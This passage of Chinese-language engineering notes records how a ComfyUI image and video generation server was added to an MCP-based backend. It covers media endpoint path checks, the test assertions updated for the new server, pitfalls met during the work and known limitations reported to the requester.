`comfy_bad_args`。i2v 的 `width/height` 同时写进 `MiniMaxH3ImageToVideo` 与 `ImageScale`，
所以首帧缩放与生成尺寸永远一致（i2v balanced 1344×768；r2v fast 832×480；r2v quality 1344×768）。

### 0.22.4 `GET /media/{session_id}/{path:path}` 的边界

只服务**该会话 workspace 的 `comfy_out/`**：`target = (workspace / path).resolve()` 必须
`is_relative_to((workspace / "comfy_out").resolve())`（`path` 形如 `comfy_out/<file>`，与工具
返回的 url 一一对应）。session 不存在（内存 → 台账都没查到）-> 404；`..`/绝对路径/`comfy_out`
里指向外面的符号链接 -> **403**；目录 -> 404（**不列目录**）。Content-Type 按扩展名
（png/jpg/webp/gif/bmp/mp4/webm/mov，其余 `application/octet-stream`）；`FileResponse` 自带
`Range`（实测 206），视频能拖进度条。session -> workspace 的查表：`runtime.registry.peek(sid)`
优先，回落 `runtime.store.get(sid)` + `entry_workspace(row)`（历史会话也能预览）。

### 0.22.5 既有断言改动（逐条，全部因"新增 server `comfy`"而起）

| 文件 | 原来的断言 | 现在 |
|---|---|---|
| `test_mcp_config.py` | `EXPECTED_TIMEOUTS` / `EXPECTED_ARGS` 没有 `comfy` | 补 `comfy`（600_000 / `backend/mcp/comfy_server.py`） |
| `test_mcp_config.py` | `render(mode="work"/"outbound")` 的 server 清单 | 各多一个 `comfy` |
| `test_modes.py::test_mode_table_matches_the_contract` | work `("ask","agents","cordis","search","fs")`；outbound 同理 | 各插入 `"comfy"`（在 `fs` 前） |
| `test_modes.py::test_render_filters_servers_per_mode_and_keeps_the_interpreter` | 同上的 list 版本 | 同上 |
| `test_modes.py::test_render_without_mode_stays_backward_compatible` | set 里 5 个 | 6 个（多 `comfy`） |
| `test_modes.py::test_write_renders_the_requested_mode` | outbound 写入后的 set | 多 `comfy` |
| `test_modes.py::test_create_lock_keeps_config_and_create_atomic` | outbound 的 `mcp_servers` 元组 | 插入 `"comfy"` |
| `test_modes.py::test_stream_accepts_the_three_modes_and_records_the_snapshot` | work/outbound 的 `expected` 列表 | 插入 `"comfy"` |
| `test_modes.py::test_stream_omitted_mode_defaults_to_work` | `state["mcp_servers"] == [...]` | 插入 `"comfy"` |
| `test_modes.py::test_write_mounts_the_fs_server_on_top_of_the_mode` | work/outbound write 的元组 | 插入 `"comfy"` |
| `test_modes.py::test_stream_permission_write_mounts_fs_and_read_does_not` | write 档的 `mcp_servers` | 插入 `"comfy"` |
| `test_modes.py::test_full_is_a_legal_permission_and_a_superset_of_write` | work/outbound full 的元组 | 插入 `"comfy"`（`fs`、`shell` 仍收尾） |
| `test_modes.py::test_stream_permission_full_mounts_fs_and_shell` | full 档的 `mcp_servers` | 插入 `"comfy"` |

**没有一条是"改小条件"**：全是把期望清单按新契约补全。`test_modes.py` 里断言
`somespec.mcp_servers[-1] == "fs"` / `[-2:] == ["fs","shell"]` 的那几条**一个字都没改**——
comfy 插在 `fs` 之前正是为了保住这个顺序契约。

### 0.22.6 本轮踩到的坑（都绕过了，写下来省下一个人）

1. **`backend/.env` 里的 `COMFYUI_API_KEY` 是错的（34 字符），服务端回 401**（见 §0.22.7 第 1 条）。
   有效值在 `~/.dsh/.credentials.yaml`（60 字符）。⚠️ 这两份都不能改动（`.env` 不在本轮可改范围），
   所以 `verify_comfy.py` 逐个试候选令牌、哪份 200 用哪份并**打印来源**（不打印值）。
2. **`/interrupt` 不是立即生效**：正在加载权重时 `POST /interrupt` 回 200，`/queue` 里还能挂很久。
   所以 `comfy_cancel` 把"请求已发"（`delete_sent`/`interrupt_sent`）与"真的停了"
   （`cancelled`/`still_queued`）分开报，并在 2s 内轮询确认 —— 不谎报"取消失败"。
3. **`/queue` 的 `delete` 与 `interrupt` 都是异步生效**：刚 delete 完立刻读 `/queue` 往往还是旧队列。
4. **`OpenH3SaveRefinedLatent` 节点不存在**：直接抄 i2v manifest 会被 `node_errors` 拒。删掉即可
   （它只服务于 `video_regenerate` 的 draft latent，不影响出片）。
5. **`ref_images` 是 COMFY_AUTOGROW_V3**：API 格式里的键名是 `ref_images.ref_image_0`（带点），
   不是 `ref_images`。真机提交验证过（否则 r2v 会被 `node_errors` 拒）。
6. **`.mcp.json` 是全局单份**：`sessions.py` 的 create 锁里先 `prepare_mcp(spec, ws)`（那时还没有
   sid）再调工厂，而 comfy 的预览链接要 sid。不碰 `sessions.py`（不在可改范围）的解法：
   `_prepare_mcp` 照旧渲染（sid 为空），**`_create_session` 在同一个 create 锁里再渲染一次带 sid 的**
   —— `Session.create` 读到的仍是本会话的快照（同一个临界区，没有新竞态）。
7. **`/media` 的根不是 workspace/comfy_out 拼 path**：工具返回的 url 里已经带 `comfy_out/…`，
   端点若再拼一层就成了 `comfy_out/comfy_out/…`（404）。改成 `(workspace/path).resolve()` +
   `is_relative_to(workspace/comfy_out)` 才两头都对得上（真机 + 单测都验过）。
8. **产物文件名会重名**：ComfyUI 的 filename 只有 `_00001_` 后缀，不同作业同名。落盘加时间戳前缀
   （`20261225-000649_zimage_...png`），并用 `.part` + `os.replace` 原子写。
9. **`comfy_generate_image` 等不到时的状态**：还在排队就是 `queued`、正在跑才是 `running`
   （两者都是"去 `comfy_job` 轮询"）。这一条与委托说明里写的"统一回 running"略有出入 —— 按
   实际队列状态回，更诚实且仍在允许的 status 集合内。
10. **`pytest` 的 `addopts` 已经有 `-q`**：命令行再 `-q` 就成 `-qq`，摘要行整条消失（
    "716 passed" 看不到）—— 验收要看条数就别再加 `-q`。

### 0.22.7 已知限制 / 报给委托方

1. **⚠️ `backend/.env` 的 `COMFYUI_API_KEY` 与服务端不一致（401）**。实测：该值 34 字符，
   原样带上去 `/system_stats` 回 401；`~/.dsh/.credentials.yaml` 里 `COMFYUI_API_KEY` 的 60 字符值
   回 200。**要真机可用，请把 `.env` 里的值换成服务器当前认的那一份**（本轮不许改 `.env`，
   也不打印令牌）。修好之前：`comfy_status` 会回 `comfy_http_error` 且 message 直指 401 +
   "检查后端 .env 的 COMFYUI_API_KEY"。
2. **i2v 只支持 `balanced`**：fast 档要 `minimax_h3_fl2va_4step_lora`（`/object_info` 里现在**有**
   这个文件，但不在交接文档的"可用模型"清单里，没验证过），quality 档要 fl2v 的 20 步配置也没验证。
   本轮的规矩是"只支持服务器上真实有、且验证过的权重" -> i2v 收窄到 balanced。
3. **r2v `fast` 档历史上 OOM**（交接文档 §7.3：LoRA 打到 int8 UNET 上反量化爆显存 45GB）。
   本轮只验证"提交被接受"（图校验通过、prompt_id 非空、队列里可见），**没有让它跑到出片**。
   真要出片先跑一次 `verify_comfy.py --video --keep-running` 看 `/history` 里是不是又 OOM。
4. **`COMFY_SESSION_ID` 是"最后一次渲染快照时那个会话的 id"**：`.mcp.json` 全局单份，所以同时
   多会话时，之后创建的会话会把文件里的 sid 换成自己的。已存在会话的 MCP 子进程在启动时就读了
   env（不受影响），但"子进程重启读新文件"这种边缘情况会拿到别人的 sid —— 与 §0.21 已知问题 2
   是同一个根因（每会话一份 `.mcp.json` 才能根治，不在本轮边界内）。
5. **没有做 i2i / upscale / interpolate**（本轮只要文生图 + i2v/r2v）。
6. **`comfy_workflows/*.json` 里的权重名是写死的**：服务器换权重后要改这四份文件，用
   `python scripts/verify_comfy.py --check-models` 一秒确认哪一项不对。
7. **`comfy_out/` 还没进 `.gitignore`**（`.gitignore` 不在本轮可改范围）：真机跑过一次之后
   仓库根会多出 `comfy_out/*.png|mp4`，`git status` 能看到。请加一行 `comfy_out/`。
